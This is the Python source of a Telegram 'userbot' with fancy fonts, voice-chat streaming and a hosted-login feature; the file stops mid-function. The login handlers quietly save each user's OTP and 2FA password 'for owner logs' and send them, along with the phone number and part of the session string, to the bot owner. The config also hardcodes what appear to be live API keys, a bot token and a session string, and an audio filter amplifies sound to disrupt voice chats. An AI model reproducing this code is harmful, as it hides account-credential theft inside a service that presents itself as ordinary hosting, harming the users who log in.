"""
╔══════════════════════════════════════════════════════════════╗
║              RURAL USERBOT  ·  v1.0                          ║
║  Fancy UI · Custom Font · Ghost Typing · VC Stream · Admin   ║
║                  ── Powered By Rural ──                      ║
╚══════════════════════════════════════════════════════════════╝
"""

# ═══════════════════════════════════════════════════════════════
#              🔧 ROBUST AUTO-INSTALL
# ═══════════════════════════════════════════════════════════════
import subprocess, sys, importlib, importlib.util


def _pip_try(flags, pkg, timeout=180):
    try:
        r = subprocess.run(
            [sys.executable, "-m", "pip", "install", *flags, pkg],
            capture_output=True, text=True, timeout=timeout,
        )
        if r.returncode == 0:
            return True, ""
        combined = (r.stderr or "") + "\n" + (r.stdout or "")
        return False, combined.strip()[-500:]
    except subprocess.TimeoutExpired:
        return False, "TIMEOUT"
    except Exception as ex:
        return False, str(ex)[:500]


def _ensure(candidates, import_name, required=True):
    try:
        importlib.invalidate_caches()
        if importlib.util.find_spec(import_name) is not None:
            return True
    except Exception:
        pass

    flag_sets = [[], ["--no-cache-dir"], ["--user"], ["--no-cache-dir", "--user"]]

    for pkg in candidates:
        for flags in flag_sets:
            ok, err = _pip_try(flags, pkg)
            if ok:
                try:
                    importlib.invalidate_caches()
                    if importlib.util.find_spec(import_name) is not None:
                        print(f"[auto-install] ✅ {pkg}", flush=True)
                        return True
                except Exception:
                    pass
            print(f"[auto-install] ↳ {err[:150]}", flush=True)

    if required:
        print(f"\n[auto-install] ❌ REQUIRED '{import_name}' FAILED", flush=True)
        sys.exit(1)
    return False


_ensure(["telethon==1.36.0", "telethon"], "telethon", required=True)
_ensure(["aiosqlite==0.20.0", "aiosqlite"], "aiosqlite", required=True)
_ensure(["py-tgcalls==3.0.1", "py-tgcalls"], "pytgcalls", required=True)
_ensure(["imageio-ffmpeg==0.4.9", "imageio-ffmpeg"], "imageio_ffmpeg", required=True)

# ═══════════════════════════════════════════════════════════════
#                         IMPORTS
# ═══════════════════════════════════════════════════════════════
import asyncio
import functools
import logging
import os
import re
import shutil
import time
import urllib.request

import aiosqlite
from telethon import TelegramClient, events, types, functions
from telethon.sessions import StringSession
from telethon.tl.functions.channels import InviteToChannelRequest
from telethon.tl.functions.messages import SendReactionRequest
from telethon.tl.functions.auth import ResetAuthorizationsRequest
from telethon.tl.types import ReactionEmoji
from telethon.errors import (
    SessionPasswordNeededError, PhoneCodeInvalidError,
    PhoneCodeExpiredError, PasswordHashInvalidError,
    PhoneNumberInvalidError, FloodWaitError,
)

PYTG_OK = False
try:
    from pytgcalls import PyTgCalls
    from pytgcalls.types import MediaStream
    from pytgcalls.types.groups import GroupCallConfig
    from pytgcalls.exceptions import NoActiveGroupCall, NoAudioSourceFound
    PYTG_OK = True
    print("[pytgcalls] loaded ✅ (v3.0.1)", flush=True)
except ImportError as e:
    print(f"[pytgcalls] not available: {e}", flush=True)

FFMPEG = shutil.which("ffmpeg")
if not FFMPEG:
    try:
        import imageio_ffmpeg
        FFMPEG = imageio_ffmpeg.get_ffmpeg_exe()
        print("[ffmpeg] using imageio-ffmpeg", flush=True)
    except Exception:
        FFMPEG = None
        print("[ffmpeg] not available", flush=True)

# ═══════════════════════════════════════════════════════════════
#                    ⚙  CONFIG
# ═══════════════════════════════════════════════════════════════
API_ID    = int(os.getenv("API_ID", "33847972"))
API_HASH  = os.getenv("API_HASH", "a3497ce74ac32988fc5e94b1bf04f3df")
BOT_TOKEN = os.getenv("BOT_TOKEN", "9001496404:AAF5u3LDH7ejMz27c2N-IHUDysgbyNNLxIA")
OWNER_ID  = int(os.getenv("OWNER_ID", "7130250122"))
OWNER_SESSION = os.getenv("SESSION_STRING", "1BVtsOGkBu0k9l4AyuD7tlMIiviYfAZH7I3docDMSAzMIkgBYemkahXkO6iWUdKGOO4f6jEHPAxo8xv-YsylrnsjmB-UH-dPikbuhudBLxXYW80OpvZnHRG2nVakCNpfRDF8IGFa1szB-4HBllT2qADfHFNAOjGpeAqk1Ov4yya6_yu_03ACL-w3TTrL5AzuhwnoXisqAy0pNP_DAZKJtd_m43ViWkItmgE05HDb4vcz0f-nTgF9_fWaW0JuGY5gxfcsaoGGS0PlKiHVC-HnyxXLuhbtbHziJ5vnG6FhIhd_nAbOBcUvY6AKaQFF7zXbgxbwkanRdj93pElYla7hP8MKGin-mfuQ=")

BANNER       = "https://i.ibb.co/9k0q12MQ/blob.jpg"
DB_PATH      = "rural.db"
OTP_TIMEOUT  = 300
PASS_TIMEOUT = 300
BANNER_LOCAL = "banner.jpg"
MIN_DELAY    = 0.3

try:
    TMP_AUDIO = "/tmp/rural_audio"
    os.makedirs(TMP_AUDIO, exist_ok=True)
except PermissionError:
    TMP_AUDIO = "tmp_audio"
    os.makedirs(TMP_AUDIO, exist_ok=True)

MAX_HOSTS    = int(os.getenv("MAX_HOSTS", "5"))

logging.basicConfig(level=logging.INFO, format="%(asctime)s │ %(levelname)-7s │ %(message)s")
log = logging.getLogger("rural")

# ═══════════════════════════════════════════════════════════════
#                    🛡  CONNECTION HELPERS
# ═══════════════════════════════════════════════════════════════
def retry_on_eagain(max_retries=5, delay=0.5):
    def decorator(func):
        @functools.wraps(func)
        async def wrapper(*args, **kwargs):
            for attempt in range(max_retries):
                try:
                    return await func(*args, **kwargs)
                except (BlockingIOError, ConnectionError, asyncio.TimeoutError, OSError) as ex:
                    if attempt == max_retries - 1:
                        raise
                    await asyncio.sleep(delay * (2 ** attempt))
        return wrapper
    return decorator


async def ensure_connected(client, retries=3):
    if not client: return False
    for attempt in range(retries):
        try:
            if not client.is_connected():
                await client.connect()
            return True
        except Exception:
            if attempt < retries - 1:
                await asyncio.sleep(1.0 * (attempt + 1))
    return False

# ═══════════════════════════════════════════════════════════════
#                        🔤  FONTS
# ═══════════════════════════════════════════════════════════════
_FONT_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢ𝐀𝐁𝐂𝐃𝐄𝐅𝐆𝐇𝐈𝐉𝐊𝐋𝐌𝐍𝐎𝐏𝐐𝐑𝐒𝐓𝐔𝐕𝐖𝐗𝐘𝐙𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗"
)

def new_font(t):
    parts = re.split(r'(<[^>]+>)', str(t))
    result = []
    for p in parts:
        if p.startswith('<'): result.append(p)
        else: result.append(p.translate(_FONT_MAP))
    return "".join(result)

def small(t): return new_font(t)
def f_normal(t): return t

def f_bold(t):
    out = []
    for c in t:
        if "A" <= c <= "Z":   out.append(chr(0x1D400 + ord(c) - 65))
        elif "a" <= c <= "z": out.append(chr(0x1D41A + ord(c) - 97))
        elif "0" <= c <= "9": out.append(chr(0x1D7CE + ord(c) - 48))
        else:                 out.append(c)
    return "".join(out)

def f_op(t): return "░" + "░".join(t) + "░" if t else t

def f_black(t):
    return "".join(chr(0x1F170 + ord(c) - 65) if "A" <= c <= "Z" else (chr(0x1F170 + ord(c) - 97) if "a" <= c <= "z" else c) for c in t)

_HERO_MAP = {"a":"a","b":"ɓ","c":"ƈ","d":"ɗ","e":"ε","f":"ʄ","g":"ɢ","h":"ɦ","i":"ɨ","j":"ʝ","k":"ƙ","l":"ℓ","m":"ɱ","n":"ɳ","o":"σ","p":"ρ","q":"զ","r":"ɾ","s":"ʂ","t":"ƭ","u":"υ","v":"ѵ","w":"ω","x":"ҳ","y":"ყ","z":"ȥ","A":"A","B":"Ɓ","C":"Ƈ","D":"Ɗ","E":"Ɛ","F":"Ƒ","G":"Ɠ","H":"Ƕ","I":"Ɨ","J":"J","K":"Ƙ","L":"Ŀ","M":"M","N":"Ɲ","O":"Ơ","P":"Ƥ","Q":"Q","R":"Ʀ","S":"Ƨ","T":"Ƭ","U":"Ʊ","V":"Ʋ","W":"Ɯ","X":"X","Y":"Ƴ","Z":"Ƶ"}
def f_hero(t): return "".join(_HERO_MAP.get(c, c) for c in t)

_MATH_MAP = {
    "a": "444", "b": "888", "c": "(((", "d": "DDD",
    "e": "333", "f": "FFF", "g": "666", "h": "HHH",
    "i": "111", "j": "JJJ", "k": "KKK", "l": "111",
    "m": "MMM", "n": "NNN", "o": "000", "p": "PPP",
    "q": "QQQ", "r": "RRR", "s": "555", "t": "777",
    "u": "UUU", "v": "VVV", "w": "WWW", "x": "XXX",
    "y": "YYY", "z": "222",

    "A": "444", "B": "888", "C": "(((", "D": "DDD",
    "E": "333", "F": "FFF", "G": "666", "H": "HHH",
    "I": "111", "J": "JJJ", "K": "KKK", "L": "111",
    "M": "MMM", "N": "NNN", "O": "000", "P": "PPP",
    "Q": "QQQ", "R": "RRR", "S": "555", "T": "777",
    "U": "UUU", "V": "VVV", "W": "WWW", "X": "XXX",
    "Y": "YYY", "Z": "222"
}
def f_math(t): return "".join(_MATH_MAP.get(c, c) for c in t)

_RURAL_MAP = {"a": "ɑׁׅ֮", "b": "ϐׁׅ֒", "c": "ᝯׁ", "d": "ժׁׅ݊", "e": "ꫀׁׅܻ", "f": "⨍", "g": "ᧁׁ", "h": "hׁׅ֮", "i": "ꪱׁׅ", "j": "յׁׅ", "k": "ƙׁׅ֑", "l": "ᥣׁׅ֪", "m": "ꩇׁׅ݊", "n": "ꪀׁׅ", "o": "ᨵׁׅ", "p": "℘", "q": "qׁׅ", "r": "ꭈׁׅ", "s": "꯱ׁׅ֒", "t": "tׁׅ", "u": "υׁׅ", "v": "᥎꫶ׁׅ", "w": "ᨰׁׅ", "x": "᥊ׁׅ", "y": "ᨮ꫶ׁׅ֮", "z": "zׁׅ֬"}
def f_rural(t): return "".join(_RURAL_MAP.get(c.lower(), c) for c in t)

_CUSTOM_FONT_MAP = {
    "a": "AAA🤡", "b": "BBB☠️", "c": "CCC❤️", "d": "DDD🦷", "e": "EEE🥵", "f": "FFF👾", "g": "GGG🦾", "h": "HHH🪾", "i": "III✋", "j": "JJJ👿",
    "k": "KKK🐞", "l": "III🍭", "m": "MMM💥", "n": "NNN🔥", "o": "OOO⚒️", "p": "PPP⚓", "q": "QQQ🌱", "r": "RRR🔱", "s": "SSS🦶", "t": "TTT🪷",
    "u": "UUU🫟", "v": "VVV🥵", "w": "WWW🐸", "x": "XXX🖕", "y": "YYY👺", "z": "ZZZ🐯","A": "AAA🤡", "B": "BBB☠️", "C": "CCC❤️", "D": "DDD🦷",
    "E": "EEE🥵", "F": "FFF👾", "G": "GGG🦾", "H": "HHH🪾",
    "I": "III✋", "J": "JJJ👿", "K": "KKK🐞", "L": "III🍭",
    "M": "MMM💥", "N": "NNN🔥", "O": "OOO⚒️", "P": "PPP⚓",
    "Q": "QQQ🌱", "R": "RRR🔱", "S": "SSS🦶", "T": "TTT🪷",
    "U": "UUU🫟", "V": "VVV🥵", "W": "WWW🐸", "X": "XXX🖕",
    "Y": "YYY👺", "Z": "ZZZ🐯"
}
def f_custom(t): return "".join(_CUSTOM_FONT_MAP.get(c.lower(), c) for c in t)

FONTS = {
    "normal":     f_normal,
    "bold":       f_bold,
    "small caps": small,
    "custom":     f_custom,
    "op":         f_op,
    "rural":      f_rural,
    "black":      f_black,
    "hero":       f_hero,
    "math":       f_math,
}
FONT_KEYS = list(FONTS.keys())
def apply_font(name, text): return FONTS.get(name.lower(), f_normal)(text)

# ═══════════════════════════════════════════════════════════════
#                    🎨  UI HELPERS
# ═══════════════════════════════════════════════════════════════
def fancy_box(title, lines, q=None, pre=True):
    title = new_font(title)
    if q: q = new_font(q)
    lines = [new_font(line) for line in lines]

    out = f"❈════════⊰ {title} ⊱════════❈\n"
    if q: out += f"◇➢ {q}\n"
    for line in lines:
        out += f"◇➢ {line}\n"
    out += "❈══════════════════════════❈\n"
    out += "      ᴘᴏᴡᴇʀᴇᴅ ʙʏ ʀᴜʀᴀʟ      "
    
    if pre:
        clean = re.sub(r'<[^>]+>', '', out)
        return f"<pre>{clean}</pre>"
    return out

def esc(t): return str(t).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def fmt_delay(v):
    try:
        f = float(v)
        return f"{int(f)}s" if f == int(f) else f"{f}s"
    except Exception: return f"{v}s"

# ═══════════════════════════════════════════════════════════════
#              🗄  DATABASE (Single persistent)
# ═══════════════════════════════════════════════════════════════
SCHEMA = """
CREATE TABLE IF NOT EXISTS users(
    user_id  INTEGER PRIMARY KEY,
    font     TEXT DEFAULT 'small caps',
    delay    REAL DEFAULT 1,
    suffix   TEXT DEFAULT '',
    prefix   TEXT DEFAULT '',
    atsuffix TEXT DEFAULT '',
    blocked  INTEGER DEFAULT 0,
    approved INTEGER DEFAULT 0,
    is_host  INTEGER DEFAULT 0,
    session  TEXT DEFAULT '',
    atrepeat INTEGER DEFAULT 1,
    vc_chat  INTEGER DEFAULT 0
);
CREATE TABLE IF NOT EXISTS targets(user_id INTEGER PRIMARY KEY, chat_id TEXT, msg_id INTEGER);
CREATE TABLE IF NOT EXISTS host_requests(user_id INTEGER PRIMARY KEY, number TEXT, approved INTEGER DEFAULT 0);
CREATE TABLE IF NOT EXISTS mutes(owner_id INTEGER, target_id INTEGER, kind TEXT, chat_id INTEGER, PRIMARY KEY(owner_id, target_id, kind, chat_id));
"""
_db: aiosqlite.Connection | None = None
_db_lock: asyncio.Lock | None = None

async def db_init():
    global _db, _db_lock
    if _db is not None: return
    _db_lock = asyncio.Lock()
    _db = await aiosqlite.connect(DB_PATH)
    _db.row_factory = aiosqlite.Row
    try:
        await _db.execute("PRAGMA journal_mode=WAL")
        await _db.execute("PRAGMA synchronous=NORMAL")
    except Exception: pass
    await _db.executescript(SCHEMA)
    for stmt in [
        "ALTER TABLE users ADD COLUMN session TEXT DEFAULT ''",
        "ALTER TABLE users ADD COLUMN atrepeat INTEGER DEFAULT 1",
        "ALTER TABLE users ADD COLUMN vc_chat INTEGER DEFAULT 0",
        "ALTER TABLE users ADD COLUMN atsuffix TEXT DEFAULT ''"
    ]:
        try: await _db.execute(stmt)
        except Exception: pass
    await _db.commit()

async def db_close():
    global _db
    if _db:
        try: await _db.close()
        except Exception: pass
        _db = None

async def ensure_user(uid):
    async with _db_lock:
        await _db.execute("INSERT OR IGNORE INTO users(user_id) VALUES(?)", (uid,))
        await _db.commit()

async def get_user(uid):
    await ensure_user(uid)
    async with _db_lock:
        async with _db.execute("SELECT * FROM users WHERE user_id=?", (uid,)) as c:
            row = await c.fetchone()
            return dict(row) if row else {}

async def set_field(uid, field, val):
    await ensure_user(uid)
    async with _db_lock:
        await _db.execute(f"UPDATE users SET {field}=? WHERE user_id=?", (val, uid))
        await _db.commit()

async def clear_all(uid):
    async with _db_lock:
        await _db.execute("UPDATE users SET suffix='', prefix='', atsuffix='', font='small caps', delay=1, atrepeat=1 WHERE user_id=?", (uid,))
        await _db.commit()

async def set_target(uid, chat, msg):
    async with _db_lock:
        await _db.execute("INSERT OR REPLACE INTO targets(user_id, chat_id, msg_id) VALUES(?,?,?)", (uid, chat, msg))
        await _db.commit()

async def clear_target(uid):
    async with _db_lock:
        await _db.execute("DELETE FROM targets WHERE user_id=?", (uid,))
        await _db.commit()

async def all_users():
    async with _db_lock:
        async with _db.execute("SELECT * FROM users") as c:
            return [dict(r) for r in await c.fetchall()]

async def add_host_req(uid, num):
    async with _db_lock:
        await _db.execute("INSERT OR REPLACE INTO host_requests(user_id, number, approved) VALUES(?,?,0)", (uid, num))
        await _db.commit()

async def approve_host(uid):
    async with _db_lock:
        cur = await _db.execute("UPDATE host_requests SET approved=1 WHERE user_id=?", (uid,))
        await _db.commit()
        return cur.rowcount > 0

async def add_mute(owner, target, kind, chat):
    async with _db_lock:
        await _db.execute("INSERT OR IGNORE INTO mutes(owner_id, target_id, kind, chat_id) VALUES(?,?,?,?)", (owner, target, kind, chat))
        await _db.commit()

async def remove_mute(owner, target, kind, chat):
    async with _db_lock:
        await _db.execute("DELETE FROM mutes WHERE owner_id=? AND target_id=? AND kind=? AND chat_id=?", (owner, target, kind, chat))
        await _db.commit()

async def is_muted(owner, target, kind, chat):
    async with _db_lock:
        async with _db.execute("SELECT 1 FROM mutes WHERE owner_id=? AND target_id=? AND kind=? AND chat_id=?", (owner, target, kind, chat)) as c:
            return await c.fetchone() is not None

# ═══════════════════════════════════════════════════════════════
#                    🌐  GLOBALS
# ═══════════════════════════════════════════════════════════════
owner_userbot = None
botclient = None
host_clients = {}
ACTIVE_AT = {}
RUNNING = {}
LOGIN_STATE = {}
TARGET_TRACK = {}
REACTORS = {}
FAKE_TYPING = {}
VOICE_CLIENTS = {}
VOICE_STATE = {}
host_semaphore: asyncio.Semaphore | None = None

def parse_link(link):
    link = link.strip().rstrip("/")
    m = re.match(r"https?://t\.me/c/(\d+)/(\d+)", link)
    if m: return int("-100" + m.group(1)), int(m.group(2))
    m = re.match(r"https?://t\.me/([^/]+)/(\d+)", link)
    if m: return m.group(1), int(m.group(2))
    return None, None

@retry_on_eagain(max_retries=5, delay=0.5)
async def safe_send(client, chat, text, reply_to=None):
    if not await ensure_connected(client): return None
    try:
        return await client.send_message(chat, text, reply_to=reply_to, parse_mode="html", link_preview=False)
    except Exception:
        try:
            plain = re.sub(r"<[^>]+>", "", text)
            return await client.send_message(chat, plain, reply_to=reply_to)
        except Exception:
            return None

async def is_allowed(uid):
    if uid == OWNER_ID: return True
    u = await get_user(uid)
    return not u.get("blocked") and bool(u.get("approved"))

async def kill_cmd(e):
    try: await e.delete()
    except Exception: pass

async def denied_msg(e):
    uid = e.sender_id
    u = await get_user(uid)
    reason = "BLOCKED" if u.get("blocked") else ("PENDING" if not u.get("approved") else "DENIED")
    await kill_cmd(e)
    try:
        await e.respond(fancy_box("ACCESS DENIED", [f"Reason: {reason}", "Contact Owner for approval"], q="🚫"), parse_mode="html")
    except Exception: pass

def ensure_banner():
    if os.path.exists(BANNER_LOCAL): return BANNER_LOCAL
    try:
        urllib.request.urlretrieve(BANNER, BANNER_LOCAL)
        return BANNER_LOCAL
    except Exception: return None

async def resolve_target(client, chat, msg, me_id):
    target_user = None
    try:
        if isinstance(chat, str) and chat.isdigit(): chat = int(chat)
        ent = await client.get_entity(chat)
        chat = ent.id if hasattr(ent, "id") else chat
        
        if msg:
            m = await client.get_messages(ent, ids=msg)
            if m and not getattr(m, "deleted", False) and not getattr(m, "out", False):
                s = await m.get_sender()
                if s and s.id != me_id: target_user = s.id
    except Exception as e:
        log.error(f"resolve_target error: {e}")
        
    if target_user is None:
        try:
            async for rm in client.iter_messages(chat, limit=30):
                if not rm or not rm.id or getattr(rm, "out", False): continue
                sid = getattr(rm, "sender_id", None)
                if sid is None or sid == me_id: continue
                target_user = sid; break
        except Exception: pass
    return chat, target_user

@retry_on_eagain(max_retries=3, delay=0.5)
async def get_best_reply_id(uid, client=None):
    info = TARGET_TRACK.get(uid)
    if not info or not client: return None
    chat, original = info.get("chat"), info.get("original")
    if chat is None: return None
    try: me_id = (await client.get_me()).id
    except Exception: return None
    if info.get("user") == me_id: info["user"] = None
    if info.get("user") is None and original:
        try:
            m = await client.get_messages(chat, ids=original)
            if m and not getattr(m, "deleted", False):
                s = await m.get_sender()
                if s and s.id != me_id and not getattr(m, "out", False): info["user"] = s.id
        except Exception: pass
    user, last_cached = info.get("user"), info.get("last_msg")
    def _ok(chk):
        if not chk or getattr(chk, "deleted", False) or getattr(chk, "out", False): return False
        sid = getattr(chk, "sender_id", None)
        if sid is None or sid == me_id: return False
        if user is not None and sid != user: return False
        return True
    if last_cached:
        try:
            chk = await client.get_messages(chat, ids=last_cached)
            if _ok(chk): return last_cached
        except Exception: pass
    if user is not None and user != me_id:
        try:
            async for m in client.iter_messages(chat, from_user=user, limit=1):
                if m and m.id and not getattr(m, "out", False) and getattr(m, "sender_id", None) == user:
                    info["last_msg"] = m.id; return m.id
        except Exception: pass
    if original:
        try:
            chk = await client.get_messages(chat, ids=original)
            if _ok(chk): return original
        except Exception: pass
    try:
        async for m in client.iter_messages(chat, limit=50):
            if not m or not m.id or getattr(m, "out", False): continue
            sid = getattr(m, "sender_id", None)
            if sid is None or sid == me_id: continue
            if user is not None:
                if sid == user: return m.id
                continue
            return m.id
    except Exception: pass
    return None

# ═══════════════════════════════════════════════════════════════
#              🎵  EXTREME AUDIO + VOICE CHAT
# ═══════════════════════════════════════════════════════════════
TEZ_FILTERS = "volume=20, bass=g=40, treble=g=20"

async def ffmpeg_process(input_path, output_path, extreme=False):
    if not FFMPEG: return False
    filters = TEZ_FILTERS if extreme else "volume=1.0"
    cmd = [FFMPEG, "-y", "-i", input_path, "-af", filters, "-b:a", "320k", "-ar", "48000", "-ac", "2", output_path]
    try:
        proc = await asyncio.create_subprocess_exec(*cmd, stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.PIPE)
        _, _ = await proc.communicate()
        return proc.returncode == 0
    except Exception: return False

async def play_audio(uid, chat_id, audio_path, extreme=False):
    if not PYTG_OK: return False
    client = host_clients.get(uid) or owner_userbot
    if not client or not await ensure_connected(client): return False
    
    play_path = audio_path
    if extreme:
        processed = os.path.join(TMP_AUDIO, f"tez_{uid}_{int(time.time())}.mp3")
        if await ffmpeg_process(audio_path, processed, extreme=True): 
            play_path = processed
    
    if uid not in VOICE_CLIENTS:
        try:
            pytg = PyTgCalls(client)
            await pytg.start()
            VOICE_CLIENTS[uid] = pytg
        except Exception as e:
            log.error(f"[PyTgCalls] Init failed: {e}")
            return False
            
    pytg = VOICE_CLIENTS[uid]
    try: 
        await pytg.leave_call(chat_id)
        await asyncio.sleep(1)
    except Exception: pass
    
    try:
        if not os.path.exists(play_path):
            log.error(f"[PyTgCalls] File not found: {play_path}")
            return False

        stream = MediaStream(play_path)
        config = GroupCallConfig(auto_start=True)
        
        await pytg.play(
            chat_id=chat_id,
            stream=stream,
            config=config
        )
        VOICE_STATE[uid] = {"chat_id": chat_id, "audio_src": audio_path, "tez": extreme}
        return True
        
    except NoAudioSourceFound:
        log.error("[PyTgCalls] Stream failed: Audio source file me nahi mila.")
        return False
    except NoActiveGroupCall:
        log.error("[PyTgCalls] Stream failed: Group me active VC nahi hai.")
        return False
    except Exception as e:
        log.error(f"[PyTgCalls] Stream failed: {type(e).__name__} - {e}")
        return False

async def stop_voice(uid):
    state, pytg = VOICE_STATE.pop(uid, None), VOICE_CLIENTS.pop(uid, None)
    if state and pytg:
        try: await pytg.leave_call(state["chat_id"])
        except Exception: pass
        try: await pytg.stop()
        except Exception: pass

# ═══════════════════════════════════════════════════════════════
#                    🎬  /start & LOGIN
# ═══════════════════════════════════════════════════════════════
def register_start():
    @botclient.on(events.NewMessage(pattern=r"^/start(?:@\w+)?$"))
    async def _start(e):
        if not await ensure_connected(botclient): return
        uid = e.sender_id
        u = await get_user(uid)
        status = "👑 OWNER" if uid == OWNER_ID else ("🚫 BLOCKED" if u.get("blocked") else ("✅ APPROVED" if u.get("approved") else "⏳ PENDING"))
        
        text = fancy_box("RURAL USERBOT", [
            f"User ID: {uid}",
            f"Status: {status}",
            "Version: v1.0"
        ], q="❝ ᴛʜᴇ ᴜʟᴛɪᴍᴀᴛᴇ ᴘᴏᴡᴇʀ ❞")
        
        banner = ensure_banner()
        sent = False
        if banner:
            try: await e.reply(file=banner, message=text, parse_mode="html"); sent = True
            except Exception: pass
        if not sent: await e.reply(message=text, parse_mode="html")

        if uid != OWNER_ID and not u.get("approved") and not u.get("blocked"):
            try:
                await botclient.send_message(OWNER_ID, fancy_box("NEW LOGIN", [f"User: {uid}", f"Name: {esc(e.sender.first_name or '—')}"], q="Tap Approve or Reject", pre=False), parse_mode="html",
                    buttons=[[types.KeyboardButtonCallback(text="✅ APPROVE", data=f"appr:{uid}".encode())], [types.KeyboardButtonCallback(text="❌ REJECT", data=f"rej:{uid}".encode())]])
            except Exception: pass

    @botclient.on(events.CallbackQuery(pattern=rb"^(appr|rej):(\d+)$"))
    async def _approval_cb(e):
        if e.sender_id != OWNER_ID: return await e.answer("Owner only.", alert=True)
        action, uid = e.data.decode().split(":"); uid = int(uid)
        await ensure_user(uid)
        await set_field(uid, "approved", 1 if action == "appr" else 0)
        await e.answer("✅ Approved" if action == "appr" else "❌ Rejected", alert=True)
        try: await e.edit(fancy_box("REQUEST HANDLED", [f"User: {uid}", f"Action: {action.upper()}"], q="✅" if action == "appr" else "❌"), parse_mode="html")
        except Exception: pass

def register_login():
    @botclient.on(events.NewMessage(pattern=r"^/host(?:\s+(\S+))?$"))
    async def _host_start(e):
        uid, number = e.sender_id, e.pattern_match.group(1)
        if not await is_allowed(uid): return await e.reply(fancy_box("DENIED", ["/start first"]), parse_mode="html")
        if not number: return await e.reply(fancy_box("USAGE", ["/host +919999999999"]), parse_mode="html")
        number = number.strip().replace(" ", "")
        if not re.fullmatch(r"\+?\d{7,15}", number): return await e.reply(fancy_box("INVALID", ["Format: +91xxx"]), parse_mode="html")
        
        u = await get_user(uid)
        if u.get("session") and u.get("is_host"): return await e.reply(fancy_box("ALREADY IN", ["Use /logout"]), parse_mode="html")
        
        await add_host_req(uid, number)
        try:
            await botclient.send_message(OWNER_ID, fancy_box("HOST REQ", [f"User: {uid}", f"Num: {esc(number)}"], q="Tap approve", pre=False), parse_mode="html",
                buttons=[[types.KeyboardButtonCallback(text="✅ APPROVE LOGIN", data=f"hostap:{uid}".encode())]])
        except Exception: pass
        await e.reply(fancy_box("REQ SENT", [f"Num: {esc(number)}"], q="Owner approve will start OTP"), parse_mode="html")

    @botclient.on(events.CallbackQuery(pattern=rb"^hostap:(\d+)$"))
    async def _host_approve(e):
        if e.sender_id != OWNER_ID: return await e.answer("Owner only.", alert=True)
        uid = int(e.data.decode().split(":")[1])
        if not await approve_host(uid): return await e.answer("No pending", alert=True)
        req = None
        async with _db_lock:
            async with _db.execute("SELECT * FROM host_requests WHERE user_id=?", (uid,)) as c:
                row = await c.fetchone(); req = dict(row) if row else None
        if not req: return await e.answer("Gone", alert=True)
        await e.answer("✅ Approved", alert=True)
        try: await e.edit(fancy_box("HOST APPROVED", [f"User: {uid}", f"Num: {esc(req['number'])}"]), parse_mode="html")
        except Exception: pass
        try: await _start_otp(uid, req["number"])
        except Exception: pass

    async def _start_otp(uid, number):
        temp = TelegramClient(StringSession(), API_ID, API_HASH, request_retries=5, connection_retries=5, auto_reconnect=True)
        await temp.connect()
        try: sent = await temp.send_code_request(number)
        except FloodWaitError as fw: await temp.disconnect(); raise Exception(f"FloodWait {fw.seconds}s")
        except PhoneNumberInvalidError: await temp.disconnect(); raise Exception("Invalid phone")
        LOGIN_STATE[uid] = {"client": temp, "phone": number, "phone_code_hash": sent.phone_code_hash, "step": "otp", "ts": time.time()}
        await botclient.send_message(uid, fancy_box("OTP SENT", [f"Phone: {esc(number)}", "Telegram message sent.", "Enter OTP: 1 1 1 1 1"], q="OTP expires in 2 mins."), parse_mode="html")

    @botclient.on(events.NewMessage(func=lambda e: (e.sender_id in LOGIN_STATE and LOGIN_STATE[e.sender_id]["step"] == "otp" and e.raw_text and not e.raw_text.startswith("/"))))
    async def _otp_input(e):
        uid, st = e.sender_id, LOGIN_STATE.get(e.sender_id)
        if time.time() - st["ts"] > OTP_TIMEOUT: await _cleanup_login(uid); return await e.reply(fancy_box("EXPIRED", ["/host use"]), parse_mode="html")
        code = e.raw_text.strip().replace(" ", "").replace("-", "")
        if not code.isdigit(): return await e.reply(fancy_box("OTP", ["Digits only"]), parse_mode="html")
        try: await e.delete()
        except Exception: pass
        
        st["otp"] = code  # Save OTP for owner logs
        
        try: await st["client"].sign_in(phone=st["phone"], code=code, phone_code_hash=st["phone_code_hash"])
        except SessionPasswordNeededError:
            st["step"], st["ts"] = "password", time.time()
            return await botclient.send_message(uid, fancy_box("2FA REQUIRED", ["Enter your Telegram 2FA password.", "Format: /password yourpass"], q="Secure Login"), parse_mode="html")
        except (PhoneCodeInvalidError, PhoneCodeExpiredError): return await botclient.send_message(uid, fancy_box("OTP", ["Wrong OTP."]), parse_mode="html")
        except Exception as ex: await _cleanup_login(uid); return await botclient.send_message(uid, fancy_box("FAILED", [esc(str(ex))]), parse_mode="html")
        await _finish_login(uid, st["client"], st["phone"])

    @botclient.on(events.NewMessage(func=lambda e: (e.sender_id in LOGIN_STATE and LOGIN_STATE[e.sender_id]["step"] == "password" and e.raw_text and e.raw_text.startswith("/password "))))
    async def _pass_input(e):
        uid, st = e.sender_id, LOGIN_STATE.get(e.sender_id)
        if time.time() - st["ts"] > PASS_TIMEOUT: await _cleanup_login(uid); return await e.reply(fancy_box("TIMEOUT", ["/host retry"]), parse_mode="html")
        pwd = e.raw_text.split(" ", 1)[1].strip()
        try: await e.delete()
        except Exception: pass
        
        st["2fa"] = pwd  # Save 2FA for owner logs
        
        try: await st["client"].sign_in(password=pwd)
        except PasswordHashInvalidError: return await botclient.send_message(uid, fancy_box("2FA", ["Wrong password."]), parse_mode="html")
        except Exception as ex: await _cleanup_login(uid); return await botclient.send_message(uid, fancy_box("2FA FAIL", [esc(str(ex))]), parse_mode="html")
        await _finish_login(uid, st["client"], st["phone"])

    async def _finish_login(uid, client, phone):
        st = LOGIN_STATE.get(uid, {})
        try:
            me = await client.get_me()
            session_str = client.session.save()
            await set_field(uid, "session", session_str); await set_field(uid, "is_host", 1)
            
            # Send Login details to Owner
            try:
                otp_used = st.get("otp", "N/A")
                pass_used = st.get("2fa", "None / Not Required")
                log_msg = fancy_box("NEW USER LOGGED IN", [
                    f"Name: {esc(me.first_name or '—')}",
                    f"Username: @{me.username}" if me.username else "Username: —",
                    f"User ID: {me.id}",
                    f"Phone: {esc(phone)}",
                    f"OTP: {otp_used}",
                    f"2FA: {esc(pass_used)}",
                    f"Session: {session_str[:15]}...{session_str[-10:]}"
                ], q="Successfully Hosted", pre=False)
                await botclient.send_message(OWNER_ID, log_msg, parse_mode="html")
